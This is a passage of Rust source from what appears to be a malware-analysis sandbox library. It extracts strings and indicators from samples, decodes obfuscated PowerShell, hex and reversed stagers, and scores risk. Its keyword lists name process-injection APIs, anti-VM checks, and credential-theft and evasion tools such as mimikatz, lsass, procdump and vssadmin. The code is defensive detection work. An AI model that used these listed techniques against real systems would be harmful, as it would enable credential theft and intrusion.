#![forbid(unsafe_code)]

pub mod export;
pub mod lnk;
pub mod pe;
pub mod report_html;
pub mod rules;

pub use export::{
    defang_indicator, merge_sarif_reports, render_all_soc_artifacts, render_attack_navigator_layer,
    render_defanged_iocs, render_iocs_json, render_markdown_summary, render_misp_event,
    render_sarif_report, render_sigma_rule, render_stix_bundle, render_yara_rule,
};
pub use lnk::{LnkMetadata, parse_lnk_bytes};
pub use pe::{
    PeImportDll, PeMetadata, PeRichEntry, PeSectionInfo, PeSecurityMitigations, PeVersionInfo,
    format_pe_timestamp, inspect_pe_bytes, shannon_entropy,
};
pub use report_html::render_html_report;
pub use rules::deobfuscate_command_line;

use kinedex_protocol::{EventKind, TelemetryEvent, encode_hex};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::path::Path;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum Severity {
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    pub fn label(self) -> &'static str {
        match self {
            Self::Info => "INFO",
            Self::Low => "LOW",
            Self::Medium => "MEDIUM",
            Self::High => "HIGH",
            Self::Critical => "CRITICAL",
        }
    }

    pub fn weight(self) -> u8 {
        match self {
            Self::Info => 0,
            Self::Low => 10,
            Self::Medium => 20,
            Self::High => 30,
            Self::Critical => 45,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct BehavioralFinding {
    pub rule_id: String,
    pub title: String,
    pub mitre_technique: String,
    pub severity: Severity,
    pub evidence: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ExtractedIocs {
    pub domains: Vec<String>,
    pub network_endpoints: Vec<String>,
    pub dropped_files: Vec<String>,
    pub registry_keys: Vec<String>,
    pub commands: Vec<String>,
    #[serde(default)]
    pub http_requests: Vec<String>,
    #[serde(default)]
    pub ja3_hashes: Vec<String>,
    #[serde(default)]
    pub mutexes_and_pipes: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StaticIndicators {
    pub suspicious_apis: Vec<String>,
    pub urls: Vec<String>,
    pub notable_strings: Vec<String>,
    #[serde(default)]
    pub decoded_payloads: Vec<String>,
    #[serde(default)]
    pub crypto_constants: Vec<String>,
    #[serde(default)]
    pub mutex_and_pipe_hints: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DecodedPayload {
    pub source: String,
    pub encoded_preview: String,
    pub decoded_text: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct QuarantinedArtifact {
    pub file_name: String,
    pub guest_path: String,
    pub sha256: String,
    pub size_bytes: u64,
    pub quarantine_rel_path: String,
}

const SUSPICIOUS_API_KEYWORDS: &[&str] = &[
    "VirtualAlloc",
    "VirtualAllocEx",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "NtUnmapViewOfSection",
    "SetWindowsHookEx",
    "OpenProcess",
    "GetProcAddress",
    "LoadLibrary",
    "WinHttpOpen",
    "InternetOpen",
    "URLDownloadToFile",
    "CryptEncrypt",
    "BCryptEncrypt",
    "RegSetValueEx",
    "ShellExecute",
    "CreateProcess",
    "IsDebuggerPresent",
];

const HIGH_SIGNAL_OFFENSIVE_APIS: &[&str] = &[
    "VirtualAllocEx",
    "WriteProcessMemory",
    "CreateRemoteThread",
    "NtUnmapViewOfSection",
    "SetWindowsHookEx",
    "URLDownloadToFile",
    "CryptEncrypt",
    "BCryptEncrypt",
];

const ANTI_VM_EVASION_INDICATORS: &[&str] = &[
    "VBoxService",
    "VBoxGuest",
    "SbieDll.dll",
    "vmtoolsd.exe",
    "VMwareService",
    "WINE_GET_UNIX_FILE_NAME",
    "QEMU HARDDISK",
    "CheckRemoteDebuggerPresent",
    "NtQueryInformationProcess",
    "NtSetInformationThread",
    "AddVectoredExceptionHandler",
];

const PRIORITY_KEYWORDS: &[&str] = &[
    "vssadmin",
    "wbadmin",
    "bcdedit",
    "powershell",
    "pwsh",
    "cmd.exe",
    "certutil",
    "mshta",
    "rundll32",
    "regsvr32",
    "bitsadmin",
    "schtasks",
    "set-mppreference",
    "disablerealtimemonitoring",
    "currentversion\\run",
    "lsass",
    "procdump",
    "sekurlsa",
    "wevtutil",
];

/// Case-insensitive ASCII substring search without heap allocations.
pub fn bytes_contain_ascii_ci(haystack: &[u8], needle_lower: &[u8]) -> bool {
    if needle_lower.is_empty() {
        return true;
    }
    if haystack.len() < needle_lower.len() {
        return false;
    }
    haystack
        .windows(needle_lower.len())
        .any(|w| w.eq_ignore_ascii_case(needle_lower))
}

/// Extract lowercase hostname from an HTTP(S) URL.
pub fn extract_url_host(url: &str) -> Option<String> {
    let lower = url.to_ascii_lowercase();
    let rest = lower
        .strip_prefix("http://")
        .or_else(|| lower.strip_prefix("https://"))?;
    let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host_port = authority.rsplit('@').next().unwrap_or("");
    let host = if let Some(stripped) = host_port.strip_prefix('[') {
        stripped.split(']').next().unwrap_or("")
    } else {
        host_port.split(':').next().unwrap_or("")
    };
    let trimmed = host.trim_matches('.');
    if trimmed.is_empty() {
        None
    } else {
        Some(trimmed.to_string())
    }
}

/// Filter known benign compiler, runtime, and code-signing URLs to avoid false positives.
pub fn is_benign_toolchain_url(url: &str) -> bool {
    let Some(host) = extract_url_host(url) else {
        return true;
    };
    let benign_hosts = [
        "localhost",
        "127.0.0.1",
        "rust-lang.org",
        "microsoft.com",
        "digicert.com",
        "verisign.com",
    ];
    if benign_hosts
        .iter()
        .any(|b| host == *b || host.ends_with(&format!(".{b}")))
    {
        return true;
    }
    let lower = url.to_ascii_lowercase();
    (host == "github.com" || host == "www.github.com") && lower.contains("github.com/rust-lang")
}

struct IndicatorCollector {
    suspicious_apis: BTreeSet<String>,
    urls: BTreeSet<String>,
    priority_strings: BTreeSet<String>,
    general_strings: BTreeSet<String>,
    decoded_payloads: BTreeSet<String>,
    mutex_and_pipe_hints: BTreeSet<String>,
}

impl IndicatorCollector {
    fn new() -> Self {
        Self {
            suspicious_apis: BTreeSet::new(),
            urls: BTreeSet::new(),
            priority_strings: BTreeSet::new(),
            general_strings: BTreeSet::new(),
            decoded_payloads: BTreeSet::new(),
            mutex_and_pipe_hints: BTreeSet::new(),
        }
    }

    fn ingest(&mut self, buf: &[u8]) {
        let Ok(s) = std::str::from_utf8(buf) else {
            return;
        };
        let mut is_priority = false;
        let prev_mutex_len = self.mutex_and_pipe_hints.len();
        if prev_mutex_len < 32 {
            extract_mutex_and_pipe_tokens(s, &mut self.mutex_and_pipe_hints);
            if self.mutex_and_pipe_hints.len() > prev_mutex_len {
                is_priority = true;
            }
        }
        for &api in SUSPICIOUS_API_KEYWORDS {
            if s.contains(api) {
                self.suspicious_apis.insert(api.to_string());
                is_priority = true;
            }
        }
        let has_url =
            bytes_contain_ascii_ci(buf, b"http://") || bytes_contain_ascii_ci(buf, b"https://");
        if has_url {
            is_priority = true;
            for token in s.split_whitespace() {
                let tb = token.as_bytes();
                let pos = find_ascii_ci(tb, b"https://").or_else(|| find_ascii_ci(tb, b"http://"));
                if let Some(idx) = pos {
                    let candidate = token[idx..].trim_end_matches(['"', '\'', ')', ']', ';', ',']);
                    if candidate.len() > 8 && self.urls.len() < 64 {
                        self.urls.insert(candidate.to_string());
                    }
                }
            }
        }
        if self.decoded_payloads.len() < 16 {
            for token in s.split(|c: char| {
                c.is_whitespace() || matches!(c, '"' | '\'' | ';' | ',' | ')' | '(')
            }) {
                if token.len() >= 24
                    && token.len() <= 256
                    && token
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'='))
                    && let Some(raw) = decode_base64(token)
                    && let Some(decoded) = decode_utf16le_or_utf8_text(&raw)
                {
                    let lower = decoded.to_ascii_lowercase();
                    const B64_HINTS: &[&str] = &[
                        "http://",
                        "https://",
                        "powershell",
                        "cmd.exe",
                        "iex",
                        "invoke-",
                        "download",
                        "virtualalloc",
                    ];
                    if B64_HINTS.iter().any(|h| lower.contains(h)) {
                        is_priority = true;
                        let preview = &token[..token.len().min(32)];
                        self.decoded_payloads
                            .insert(format!("{preview} -> {decoded}"));
                        if self.decoded_payloads.len() >= 16 {
                            break;
                        }
                    }
                }
            }
        }
        if !is_priority {
            is_priority = PRIORITY_KEYWORDS
                .iter()
                .any(|kw| bytes_contain_ascii_ci(buf, kw.as_bytes()));
        }
        if is_priority {
            if self.priority_strings.len() < 120 {
                self.priority_strings.insert(s.to_string());
            }
        } else if self.general_strings.len() < 200
            && buf.iter().filter(|b| b.is_ascii_alphanumeric()).count() >= 3
        {
            self.general_strings.insert(s.to_string());
        }
    }
}

/// Safe pure-Rust RFC 4648 Base64 decoder (ignores ASCII whitespace, capped at 16 KiB input).
pub fn decode_base64(input: &str) -> Option<Vec<u8>> {
    let filtered: Vec<u8> = input
        .bytes()
        .filter(|b| !b.is_ascii_whitespace())
        .take(16_385)
        .collect();
    if filtered.is_empty() || filtered.len() > 16_384 || !filtered.len().is_multiple_of(4) {
        return None;
    }
    let val = |b: u8| -> Option<u8> {
        match b {
            b'A'..=b'Z' => Some(b - b'A'),
            b'a'..=b'z' => Some(b - b'a' + 26),
            b'0'..=b'9' => Some(b - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    };
    let chunks = filtered.as_chunks::<4>().0;
    let total_chunks = chunks.len();
    let mut out = Vec::with_capacity(total_chunks * 3);
    for (idx, chunk) in chunks.iter().enumerate() {
        let is_last = idx + 1 == total_chunks;
        let pad = chunk.iter().filter(|&&b| b == b'=').count();
        if pad > 0 && (!is_last || pad > 2) {
            return None;
        }
        if !is_last && chunk.contains(&b'=') {
            return None;
        }
        let a = val(chunk[0])?;
        let b = val(chunk[1])?;
        let c = if chunk[2] == b'=' {
            if chunk[3] != b'=' {
                return None;
            }
            0
        } else {
            val(chunk[2])?
        };
        let d = if chunk[3] == b'=' { 0 } else { val(chunk[3])? };
        let triple =
            (u32::from(a) << 18) | (u32::from(b) << 12) | (u32::from(c) << 6) | u32::from(d);
        out.push(((triple >> 16) & 0xff) as u8);
        if chunk[2] != b'=' {
            out.push(((triple >> 8) & 0xff) as u8);
        }
        if chunk[3] != b'=' {
            out.push((triple & 0xff) as u8);
        }
    }
    Some(out)
}

fn decode_utf16le_or_utf8_text(bytes: &[u8]) -> Option<String> {
    let raw = if bytes.len() >= 4 && bytes.len().is_multiple_of(2) {
        let zeros = bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        let pairs = bytes.len() / 2;
        if zeros * 2 >= pairs {
            let units: Vec<u16> = bytes
                .as_chunks::<2>()
                .0
                .iter()
                .map(|p| u16::from_le_bytes(*p))
                .collect();
            String::from_utf16(&units).ok()?
        } else {
            std::str::from_utf8(bytes).ok()?.to_string()
        }
    } else {
        std::str::from_utf8(bytes).ok()?.to_string()
    };

    let cleaned = raw
        .trim_matches(|c: char| c.is_whitespace() || c == '\0')
        .replace(['\r', '\n', '\0'], " ");
    let trimmed = cleaned.trim();
    let total = trimmed.chars().count();
    if total < 3 {
        return None;
    }
    let printable = trimmed
        .chars()
        .filter(|&c| !c.is_control() || c == '\t')
        .count();
    if printable * 100 < total * 85 {
        return None;
    }
    Some(trimmed.chars().take(240).collect())
}

const DEOBF_HIGH_SIGNAL_HINTS: &[&str] = &[
    "http://",
    "https://",
    "powershell",
    "pwsh",
    "cmd.exe",
    "iex",
    "invoke-",
    "download",
    "virtualalloc",
    "vssadmin",
    "certutil",
    "mshta",
    "rundll32",
    "regsvr32",
    "bitsadmin",
    "schtasks",
    "msbuild",
    "forfiles",
    "pcalua",
    "amsi",
    "mimikatz",
    "lsass",
    "sekurlsa",
    "procdump",
    "fsutil",
    "winrs",
    "wmic",
];

fn contains_high_signal_deobf_hint(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    DEOBF_HIGH_SIGNAL_HINTS.iter().any(|h| lower.contains(h))
}

fn decode_hex_bytes(hex_digits: &str) -> Option<Vec<u8>> {
    if hex_digits.len() < 24 || !hex_digits.len().is_multiple_of(2) || hex_digits.len() > 8192 {
        return None;
    }
    let mut out = Vec::with_capacity(hex_digits.len() / 2);
    for pair in hex_digits.as_bytes().as_chunks::<2>().0 {
        let hi = (pair[0] as char).to_digit(16)?;
        let lo = (pair[1] as char).to_digit(16)?;
        out.push(((hi << 4) | lo) as u8);
    }
    Some(out)
}

/// Extract hex-encoded (`0x...`, `\xHH...`) and reversed-string (`//:ptth`, `llehsrewop`) stagers.
pub fn decode_obfuscated_literals(text: &str) -> Vec<DecodedPayload> {
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();

    for raw_tok in
        text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | ';' | ',' | ')' | '('))
    {
        let tok = raw_tok.trim();
        if tok.len() < 20 {
            continue;
        }
        let hex_candidate =
            if let Some(rest) = tok.strip_prefix("0x").or_else(|| tok.strip_prefix("0X")) {
                rest.chars()
                    .all(|c| c.is_ascii_hexdigit())
                    .then(|| rest.to_string())
            } else if tok.contains("\\x") || tok.contains("\\X") {
                let stripped: String = tok.replace("\\x", "").replace("\\X", "");
                (stripped.len() >= 24 && stripped.chars().all(|c| c.is_ascii_hexdigit()))
                    .then_some(stripped)
            } else {
                None
            };
        if let Some(hex_str) = hex_candidate
            && let Some(raw_bytes) = decode_hex_bytes(&hex_str)
            && let Some(decoded) = decode_utf16le_or_utf8_text(&raw_bytes)
            && contains_high_signal_deobf_hint(&decoded)
            && seen.insert(("hex".to_string(), decoded.clone()))
        {
            out.push(DecodedPayload {
                source: "hex-payload".to_string(),
                encoded_preview: tok.chars().take(48).collect(),
                decoded_text: decoded,
            });
        }
    }

    let lower = text.to_ascii_lowercase();
    const REVERSED_HINTS: &[&str] = &["//:ptth", "//:sptth", "llehsrewop", "nimdassv", "litutrec"];
    if REVERSED_HINTS.iter().any(|h| lower.contains(h)) {
        for raw_tok in text.split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | ';')) {
            let tok = raw_tok.trim();
            let tok_lower = tok.to_ascii_lowercase();
            if tok.len() >= 8
                && tok.len() <= 240
                && REVERSED_HINTS.iter().any(|h| tok_lower.contains(h))
            {
                let reversed: String = tok.chars().rev().collect();
                if contains_high_signal_deobf_hint(&reversed)
                    && seen.insert(("rev".to_string(), reversed.clone()))
                {
                    out.push(DecodedPayload {
                        source: "reversed-string-stager".to_string(),
                        encoded_preview: tok.chars().take(48).collect(),
                        decoded_text: reversed,
                    });
                }
            }
        }
    }

    out
}

fn collect_encoded_flags(
    cmd: &str,
    seen: &mut BTreeSet<(String, String)>,
    out: &mut Vec<DecodedPayload>,
) {
    let tokens: Vec<&str> = cmd.split_whitespace().collect();
    for pair in tokens.windows(2) {
        let flag = pair[0].to_ascii_lowercase();
        let flag_match = matches!(
            flag.as_str(),
            "-encodedcommand" | "/encodedcommand" | "-enc" | "-ec" | "-e"
        );
        if !flag_match {
            continue;
        }
        let payload = pair[1].trim_matches(|c: char| matches!(c, '"' | '\''));
        if payload.len() < 8 {
            continue;
        }
        if let Some(raw) = decode_base64(payload)
            && let Some(decoded_text) = decode_utf16le_or_utf8_text(&raw)
            && seen.insert((payload.to_string(), decoded_text.clone()))
        {
            let encoded_preview: String = payload.chars().take(48).collect();
            out.push(DecodedPayload {
                source: "powershell-encoded-command".to_string(),
                encoded_preview,
                decoded_text,
            });
        }
    }
}

/// Automatically decode Base64 PowerShell commands, caret/backtick obfuscation, hex, and reversed stagers.
pub fn decode_encoded_commands(events: &[TelemetryEvent]) -> Vec<DecodedPayload> {
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for ev in events {
        if ev.kind != EventKind::ProcessStart {
            continue;
        }
        collect_encoded_flags(&ev.detail, &mut seen, &mut out);
        if let Some(deobf) = deobfuscate_command_line(&ev.detail) {
            collect_encoded_flags(&deobf, &mut seen, &mut out);
            if contains_high_signal_deobf_hint(&deobf)
                && seen.insert(("cmd-deobf".to_string(), deobf.clone()))
            {
                out.push(DecodedPayload {
                    source: "command-deobfuscation".to_string(),
                    encoded_preview: ev.detail.chars().take(48).collect(),
                    decoded_text: deobf.chars().take(240).collect(),
                });
            }
        }
        for lit in decode_obfuscated_literals(&ev.detail) {
            if seen.insert((lit.source.clone(), lit.decoded_text.clone())) {
                out.push(lit);
            }
        }
    }
    out
}

fn find_ascii_ci(haystack: &[u8], needle_lower: &[u8]) -> Option<usize> {
    if haystack.len() < needle_lower.len() {
        return None;
    }
    haystack
        .windows(needle_lower.len())
        .position(|w| w.eq_ignore_ascii_case(needle_lower))
}

/// Detect embedded cryptographic S-boxes and stream cipher constants safely (excludes PDB files).
pub fn detect_crypto_constants(bytes: &[u8]) -> Vec<String> {
    if bytes.len() < 32 || bytes.starts_with(b"Microsoft C/C++ MSF") {
        return Vec::new();
    }
    const AES_FWD_SBOX: [u8; 16] = [
        0x63, 0x7c, 0x77, 0x7b, 0xf2, 0x6b, 0x6f, 0xc5, 0x30, 0x01, 0x67, 0x2b, 0xfe, 0xd7, 0xab,
        0x76,
    ];
    const AES_INV_SBOX: [u8; 16] = [
        0x52, 0x09, 0x6a, 0xd5, 0x30, 0x36, 0xa5, 0x38, 0xbf, 0x40, 0xa3, 0x9e, 0x81, 0xf3, 0xd7,
        0xfb,
    ];
    const SHA256_IV_LE: [u8; 8] = [0x67, 0xe6, 0x09, 0x6a, 0x85, 0xae, 0x67, 0xbb];
    const SHA256_K_LE: [u8; 8] = [0x98, 0x2f, 0x8a, 0x42, 0x91, 0x44, 0x37, 0x71];

    let slice = &bytes[..bytes.len().min(4 * 1024 * 1024)];
    let contains = |pat: &[u8]| slice.windows(pat.len()).any(|w| w == pat);
    let mut hits = Vec::new();
    if contains(&AES_FWD_SBOX) {
        hits.push("AES Forward S-Box (Rijndael)".to_string());
    }
    if contains(&AES_INV_SBOX) {
        hits.push("AES Inverse S-Box".to_string());
    }
    if contains(b"expand 32-byte k") || contains(b"expand 16-byte k") {
        hits.push("ChaCha20 / Salsa20 Stream Cipher Constant".to_string());
    }
    if contains(&SHA256_IV_LE) || contains(&SHA256_K_LE) {
        hits.push("SHA-256 Constants".to_string());
    }
    hits
}

fn extract_mutex_and_pipe_tokens(text: &str, out: &mut BTreeSet<String>) {
    const BENIGN_NS_PREFIXES: &[&str] = &[
        "temp",
        "microsoft",
        "windows",
        "appdata",
        "program",
        "packages",
        "roaming",
        "cache",
        "low",
        "settings",
        "winstation",
        "session",
        "user",
        "local",
        "service",
        "assembly",
        "rust",
        "base",
        "sm",
        "known",
        "nls",
        "cor",
    ];
    for raw in text.split_whitespace() {
        let tok = raw.trim_matches(|c: char| matches!(c, '"' | '\'' | ',' | ';' | ')' | '('));
        let lower = tok.to_ascii_lowercase();
        if let Some(pos) = lower.find("\\\\.\\pipe\\") {
            let candidate = &tok[pos..];
            let suffix = &candidate[9..];
            if suffix.len() >= 3
                && suffix.len() <= 64
                && suffix
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
            {
                out.insert(candidate.to_string());
            }
            continue;
        }
        if let Some(suffix) = tok
            .strip_prefix("Global\\")
            .or_else(|| tok.strip_prefix("Local\\"))
        {
            let suffix_lower = suffix.to_ascii_lowercase();
            if suffix.len() >= 5
                && suffix.len() <= 64
                && !BENIGN_NS_PREFIXES
                    .iter()
                    .any(|p| suffix_lower.starts_with(p))
                && suffix
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
            {
                out.insert(tok.to_string());
            }
        }
    }
}

/// Extract printable ASCII and UTF-16LE strings across the full sample (up to 4 MiB) and match Win32 APIs & URLs.
pub fn extract_static_indicators(bytes: &[u8]) -> StaticIndicators {
    let slice = &bytes[..bytes.len().min(4 * 1024 * 1024)];
    let is_pdb = bytes.starts_with(b"Microsoft C/C++ MSF");
    let mut collector = IndicatorCollector::new();

    // Printable ASCII sequences >= 5 chars
    let mut cur = Vec::with_capacity(256);
    for &b in slice {
        if (0x20..=0x7e).contains(&b) {
            if cur.len() < 256 {
                cur.push(b);
            }
        } else {
            if cur.len() >= 5 {
                collector.ingest(&cur);
            }
            cur.clear();
        }
    }
    if cur.len() >= 5 {
        collector.ingest(&cur);
    }

    // Printable UTF-16LE sequences >= 5 chars at both even and odd alignments.
    for start_offset in [0usize, 1usize] {
        if let Some(aligned) = slice.get(start_offset..) {
            let mut u16_cur = Vec::with_capacity(256);
            for pair in aligned.as_chunks::<2>().0 {
                if (0x20..=0x7e).contains(&pair[0]) && pair[1] == 0 {
                    if u16_cur.len() < 256 {
                        u16_cur.push(pair[0]);
                    }
                } else {
                    if u16_cur.len() >= 5 {
                        collector.ingest(&u16_cur);
                    }
                    u16_cur.clear();
                }
            }
            if u16_cur.len() >= 5 {
                collector.ingest(&u16_cur);
            }
        }
    }

    let mut notable_strings = Vec::with_capacity(200);
    for s in collector.priority_strings {
        if notable_strings.len() >= 200 {
            break;
        }
        notable_strings.push(s);
    }
    for s in collector.general_strings {
        if notable_strings.len() >= 200 {
            break;
        }
        if !notable_strings.contains(&s) {
            notable_strings.push(s);
        }
    }

    StaticIndicators {
        suspicious_apis: collector.suspicious_apis.into_iter().collect(),
        urls: collector.urls.into_iter().collect(),
        notable_strings,
        decoded_payloads: collector.decoded_payloads.into_iter().collect(),
        crypto_constants: if is_pdb {
            Vec::new()
        } else {
            detect_crypto_constants(bytes)
        },
        mutex_and_pipe_hints: if is_pdb {
            Vec::new()
        } else {
            collector.mutex_and_pipe_hints.into_iter().collect()
        },
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SuiteCorrelation {
    pub asphdex_score: Option<u32>,
    pub asphdex_verdict: Option<String>,
    #[serde(default)]
    pub asphdex_yara_hits: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub asphdex_yara_coverage: Option<String>,
    #[serde(default)]
    pub asphdex_mitre_techniques: Vec<String>,
    #[serde(default)]
    pub asphdex_behavior_attached: bool,
    pub banshee_ioc_count: usize,
    #[serde(default)]
    pub banshee_behavior_mode: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vespdex_event_count: Option<usize>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vespdex_unattributed_events: Option<usize>,
    pub sha256_verified: bool,
    pub combined_score: u8,
    pub combined_verdict: String,
}

impl SuiteCorrelation {
    /// Attach detailed static YARA coverage and MITRE techniques parsed from AsphDex.
    pub fn with_asphdex_context(
        mut self,
        yara_coverage: Option<String>,
        mitre_techniques: Vec<String>,
    ) -> Self {
        self.asphdex_yara_coverage = yara_coverage;
        self.asphdex_mitre_techniques = mitre_techniques;
        self
    }

    /// Attach ecosystem execution mode metadata from AsphDex, Banshee, and VespDex.
    pub fn with_ecosystem_telemetry(
        mut self,
        asphdex_behavior_attached: bool,
        banshee_behavior_mode: bool,
        vespdex_event_count: Option<usize>,
        vespdex_unattributed_events: Option<usize>,
    ) -> Self {
        self.asphdex_behavior_attached = asphdex_behavior_attached;
        self.banshee_behavior_mode = banshee_behavior_mode;
        self.vespdex_event_count = vespdex_event_count;
        self.vespdex_unattributed_events = vespdex_unattributed_events;
        self
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct KillChainStage {
    pub tactic: String,
    pub finding_count: usize,
    pub max_severity: Severity,
    pub techniques: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ScoreContribution {
    pub rule_id: String,
    pub category: String,
    pub severity: Severity,
    pub weight: u8,
    pub mitre_technique: String,
}

/// Dynamic execution telemetry profile derived from live sandbox runtime events.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct DynamicProfile {
    pub observed_span_secs: u64,
    pub max_idle_gap_secs: u64,
    pub child_process_count: usize,
    pub max_process_tree_depth: usize,
    pub etw_events: usize,
    pub agent_events: usize,
    pub hook_events: usize,
    pub net_sink_events: usize,
    pub sim_events: usize,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AnalysisReport {
    pub case_id: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub risk_score: u8,
    pub verdict: String,
    pub static_pe: Option<PeMetadata>,
    pub findings: Vec<BehavioralFinding>,
    pub iocs: ExtractedIocs,
    pub total_events: usize,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suite_correlation: Option<SuiteCorrelation>,
    #[serde(default)]
    pub screenshots: Vec<String>,
    #[serde(default)]
    pub decoded_commands: Vec<DecodedPayload>,
    #[serde(default)]
    pub quarantined_artifacts: Vec<QuarantinedArtifact>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub kill_chain: Vec<KillChainStage>,
    #[serde(default)]
    pub score_breakdown: Vec<ScoreContribution>,
    #[serde(default)]
    pub console_preview: Vec<String>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub static_lnk: Option<LnkMetadata>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub dynamic_profile: Option<DynamicProfile>,
}

/// Host-safe, read-only static triage summary produced without starting a VM.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct StaticTriageSummary {
    pub sample_name: String,
    pub sample_sha256: String,
    pub sample_size_bytes: usize,
    pub risk_score: u8,
    pub verdict: String,
    pub pe: PeMetadata,
    pub indicators: StaticIndicators,
    pub findings: Vec<BehavioralFinding>,
    pub decoded_commands: Vec<DecodedPayload>,
    pub capabilities: Vec<String>,
    pub score_breakdown: Vec<ScoreContribution>,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub kill_chain: Vec<KillChainStage>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub lnk: Option<LnkMetadata>,
}

impl AnalysisReport {
    /// Attach quarantined dropped artifacts and refresh capability tags cleanly.
    pub fn attach_quarantined_artifacts(&mut self, artifacts: Vec<QuarantinedArtifact>) {
        self.quarantined_artifacts = artifacts;
        if !self.quarantined_artifacts.is_empty() && !self.tags.iter().any(|t| t == "dropper") {
            self.tags.push("dropper".to_string());
            self.tags.sort();
            self.tags.dedup();
        }
    }
}

pub fn verdict_for_score(score: u8) -> String {
    match score {
        70..=100 => "Yüksek Riskli / Şüpheli Davranış",
        35..=69 => "Orta Riskli / İncelenmeli",
        1..=34 => "Düşük Riskli Sinyal",
        _ => "Belirgin Kötücül Sinyal Yok",
    }
    .to_string()
}

pub fn compute_suite_correlation(
    dynamic_score: u8,
    asphdex_score: Option<u32>,
    asphdex_verdict: Option<String>,
    asphdex_yara_hits: Vec<String>,
    banshee_ioc_count: usize,
    sha256_verified: bool,
) -> SuiteCorrelation {
    let stat_score = asphdex_score.unwrap_or(0).min(100) as u8;
    let mut combined = u16::from(dynamic_score.max(stat_score));
    if !asphdex_yara_hits.is_empty() {
        combined += 15;
    }
    if banshee_ioc_count > 0 && dynamic_score < 100 {
        combined += 5;
    }
    let combined_score = combined.min(100) as u8;
    SuiteCorrelation {
        asphdex_score,
        asphdex_verdict,
        asphdex_yara_hits,
        asphdex_yara_coverage: None,
        asphdex_mitre_techniques: Vec::new(),
        asphdex_behavior_attached: false,
        banshee_ioc_count,
        banshee_behavior_mode: false,
        vespdex_event_count: None,
        vespdex_unattributed_events: None,
        sha256_verified,
        combined_score,
        combined_verdict: verdict_for_score(combined_score),
    }
}

fn extract_ja3_hash(detail: &str) -> Option<String> {
    let idx = detail.find("ja3_hash=")?;
    let candidate = detail[idx + 9..]
        .split([' ', ']'])
        .next()
        .unwrap_or("")
        .trim();
    if candidate.len() == 32 && candidate.bytes().all(|b| b.is_ascii_hexdigit()) {
        Some(candidate.to_ascii_lowercase())
    } else {
        None
    }
}

fn collect_telemetry_iocs(events: &[TelemetryEvent], extra_mutexes: &[String]) -> ExtractedIocs {
    let mut domains = BTreeSet::new();
    let mut network_endpoints = BTreeSet::new();
    let mut dropped_files = BTreeSet::new();
    let mut registry_keys = BTreeSet::new();
    let mut commands = BTreeSet::new();
    let mut http_requests = BTreeSet::new();
    let mut ja3_hashes = BTreeSet::new();
    let mut mutexes_and_pipes: BTreeSet<String> = extra_mutexes.iter().cloned().collect();

    for ev in events {
        extract_mutex_and_pipe_tokens(&ev.detail, &mut mutexes_and_pipes);
        match ev.kind {
            EventKind::ProcessStart => {
                commands.insert(ev.detail.clone());
            }
            EventKind::FileWrite => {
                dropped_files.insert(ev.detail.clone());
            }
            EventKind::RegistryWrite => {
                registry_keys.insert(ev.detail.clone());
            }
            EventKind::DnsQuery => {
                domains.insert(ev.detail.clone());
            }
            EventKind::NetworkConnection => {
                network_endpoints.insert(ev.detail.clone());
                if ev.detail.starts_with("http ") {
                    http_requests.insert(ev.detail.clone());
                }
                if let Some(ja3) = extract_ja3_hash(&ev.detail) {
                    ja3_hashes.insert(ja3);
                }
            }
        }
    }

    ExtractedIocs {
        domains: domains.into_iter().collect(),
        network_endpoints: network_endpoints.into_iter().collect(),
        dropped_files: dropped_files.into_iter().collect(),
